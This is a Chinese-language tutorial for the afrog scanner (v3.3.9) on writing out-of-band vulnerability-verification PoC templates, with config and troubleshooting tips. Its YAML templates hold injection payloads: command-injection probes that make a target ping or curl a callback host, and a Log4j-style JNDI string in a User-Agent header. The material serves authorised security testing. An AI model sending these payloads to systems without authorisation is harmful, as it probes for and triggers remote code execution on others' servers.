# OOB 体系大升级：新版写法与证据教程（v3.3.9）

适用版本：**afrog v3.3.9+**

这篇文章手把手带你把 **OOB（带外验证）PoC** 写对、写稳、写得“可复核”。你会学到：
- OOB 是什么、为什么需要它
- **旧写法 vs 新写法** 到底差在哪（最重要）
- 推荐的 OOB PoC 模板（直接复制就能用）
- `oobCheck(...)` 超时怎么选（dns=5 / http=3）
- `oobEvidence()` 与 `oob_evidence` 证据如何在报告里展示
- 常见失败原因与排查思路

---

## 1. 什么是 OOB？

有些漏洞就算打成功，也**不会在 HTTP 响应里回显**（例如：命令执行但没回显、SSRF、XXE、JNDI 等）。  
这时我们会让目标“偷偷访问”一个我们控制的域名/URL，然后去 OOB 平台查询有没有收到这次访问记录：
- 收到记录 = 目标确实执行了你的 payload（或至少走到了出网链路）
- 收不到记录 = 可能没触发/目标不出网/被拦截/超时不够等

你可以把 OOB 理解为：**让目标去“敲门”，你在门口等“回声”**。

---

## 2. v3.3.9 的核心升级是什么？

从 v3.3.9 起，Afrog 对 OOB 做了“底层大升级”，但对 PoC 作者的目标只有一个：**PoC 写法更简单，命中更稳定，证据更清晰**。

### 2.1 你能直接感知到的变化
- **PoC 写法更短**：不再强制你在 `set:` 里初始化 `oob`，默认就有 `oob` 变量可用
- **只保留一种主流程**：`{{oob.DNS}} / {{oob.HTTP}} + oobCheck(protocol, timeout)`，命中后用 `oobEvidence()` 或自动证据 `oob_evidence`
- **证据更“像证据”**：不再只是随便截一段平台返回 body，而是“摘要 + 最近几条命中记录”，便于复核和写报告

### 2.2 底层发生了什么
Afrog 把 OOB 的命中处理从“粗暴 contains”升级为“事件系统”：
1. **轮询平台返回** → 尽可能拆成“记录条目（Record）”
2. 对记录做 **去重**（避免平台重复返回导致误判/噪声）
3. 在本地做 **事件缓存**（短时间内重复 check 可以秒回）
4. 输出更友好的 **证据摘要**（给人看的证据，不只是给机器看的）

---

## 3. 旧写法 vs 新写法

### 3.1 旧写法（你可能见过）

常见旧写法长这样（注意：旧写法的关键是 `oobCheck(oob, protocol, timeout)`）：

```yaml
set:
  oob: oob()
 
rules:
  r0:
    request:
      method: GET
      path: /?dns=ping%20{{oob.DNS}}
    expression: oobCheck(oob, oob.ProtocolDNS, 3)

expression: r0()
```

旧写法存在两个典型问题：
- **写法更啰嗦**：需要 `set: oob: oob()`
- **平台差异导致“严格 token 验证”很难做**：有的平台只返回 subdomain、不返回完整 URL path/query，导致你写再严谨也验证不了

### 3.2 新写法（v3.3.9+ 推荐）

新写法更像 nuclei 的风格：**变量直接用，check 就一句**。

```yaml
rules:
  r0:
    request:
      method: GET
      path: /?dns=ping%20{{oob.DNS}}
    expression: oobCheck(oob.ProtocolDNS, 5)

expression: r0()
```

你只需要记住：
- `{{oob.DNS}}` / `{{oob.HTTP}}`：触发目标出网
- `oobCheck(protocol, timeout)`：等待平台命中（推荐：dns=5 / http=3）
- 命中后：
  - **自动**在结果里附带 `oob_evidence`
  - 需要在表达式/输出里用证据时，可以调用 `oobEvidence()`

---

## 4. 新版最推荐的 OOB PoC 模板（直接复制可用）

下面 3 个模板覆盖 90% 的 OOB 场景。新手建议先从这 3 个模板抄起来，再根据业务改 payload。

### 模板 1：DNS 外带（推荐，新手首选）

```yaml
id: demo-oob-dns

info:
  name: Demo OOB DNS
  author: your-name
  severity: info

rules:
  r0:
    request:
      method: GET
      path: /?dns=ping%20{{oob.DNS}}
    expression: oobCheck("dns", 5)

expression: r0()
```

### 模板 2：HTTP 外带（常用于 SSRF / curl / wget）

```yaml
id: demo-oob-http

info:
  name: Demo OOB HTTP
  author: your-name
  severity: info

rules:
  r0:
    request:
      method: GET
      path: /?http=curl%20{{oob.HTTP}}
    expression: oobCheck("http", 3)

expression: r0()
```

### 模板 3：JNDI（DNS 观测，Log4j 类常用）

```yaml
id: demo-oob-jndi

info:
  name: Demo OOB JNDI (DNS Observe)
  author: your-name
  severity: info

rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        User-Agent: "${jndi:ldap://{{oob.DNS}}/a}"
    expression: oobCheck("dns", 5)

expression: r0()
```

---

## 5. `oobCheck` 的 timeout 怎么选？（新手照抄）

- **HTTP OOB**：一般 `3` 秒（链路更直、更快）
- **DNS OOB**：一般 `5` 秒（解析缓存/链路抖动更多）
- 如果你怀疑触发是异步任务（队列/定时任务），可以逐步加到 `8~15` 秒

推荐写法（把“触发条件”与“等待命中”组合，减少误报）：

```yaml
expression: oobCheck("http", 3)
```

---

## 6. 新版 OOB 结果怎么看？（证据在哪里）

命中后你会看到三处都能拿到证据：
- **终端输出**
- **report.html**（漏洞详情里会显示 OOB Evidence）
- **AfrogWeb**（漏洞详情里显示 `oob_evidence`）

证据字段名是：`oob_evidence`  
内容大致长这样（第一行是摘要，下面是最近几条命中记录/摘要）：

```
protocol=dns count=2 last_at=2026-02-27T11:11:11.111Z
<recent records...>
```

---

## 7. 配置 OOB 平台（小白一步到位）

Afrog 配置文件默认路径：
`$HOME/.config/afrog/afrog-config.yaml`

常用平台配置示例（字段以配置结构为准）：

### 7.1 ceye（常用）
```yaml
reverse:
  ceye:
    api-key: "你的-api-key"
    domain: "xxx.ceye.io"
```

### 7.2 dnslog.cn（免 key，但不稳定）
```yaml
reverse:
  dnslogcn:
    domain: "dnslog.cn"
```

### 7.3 alphalog / xray / revsuit（自建/团队平台）
```yaml
reverse:
  alphalog:
    domain: "你的反连域名"
    api_url: "http(s)://你的alphalog-api"
  xray:
    x_token: "xray-token"
    domain: "你的反连域名"
    api_url: "http://x.x.x.x:8777"
  revsuit:
    token: "revsuit-token"
    dns_domain: "你的dns域名"
    http_url: "http(s)://你的http地址"
    api_url: "http(s)://你的api地址"
```

运行时选择 OOB 适配器（示例）：
```bash
afrog -t https://example.com -oob ceyeio
afrog -t https://example.com -oob alphalog
```

---

## 8. 常见问题（新手排错清单）

### 8.1 `oobCheck(...)` 一直不命中
按优先级检查：
1. 目标是否能出网（很多内网/高安全环境 DNS/HTTP 都被拦）
2. payload 是否真的被执行（建议先做一个“有回显”的验证点再上 OOB）
3. timeout 是否太短（DNS 先试 5，再加到 8~15）
4. OOB 平台是否可用（平台宕机/接口异常/账户权限问题）

### 8.2 `report.html` 有证据，但 AfrogWeb 没有
通常是 Web API 返回的 `extractor` 结构不兼容导致前端读不到。v3.3.9 已对 `extractor` 做了兼容归一，升级到 v3.3.9+ 即可。

### 8.3 为什么建议 DNS=5 / HTTP=3？
因为经验上：
- HTTP 回连更“直”，3 秒通常够用
- DNS 更容易受缓存/解析链路影响，5 秒更稳

---

## 9. 老用户迁移指南（从旧 PoC 秒变新 PoC）

你只需要做两件事：
1. 把旧的 `oobCheck(oob, protocol, timeout)` 改成 `oobCheck(protocol, timeout)`
2. 删掉 `set: oob: oob()`

示例迁移：

```diff
 set:
-  oob: oob()

 rules:
   r0:
     request:
       method: GET
       path: /?dns=ping%20{{oob.DNS}}
-    expression: oobCheck(oob, oob.ProtocolDNS, 3)
+    expression: oobCheck(oob.ProtocolDNS, 5)
```

迁移只是“语法转换”，迁移完建议你用真实目标/靶场跑一遍，确认 PoC 扫描可用。

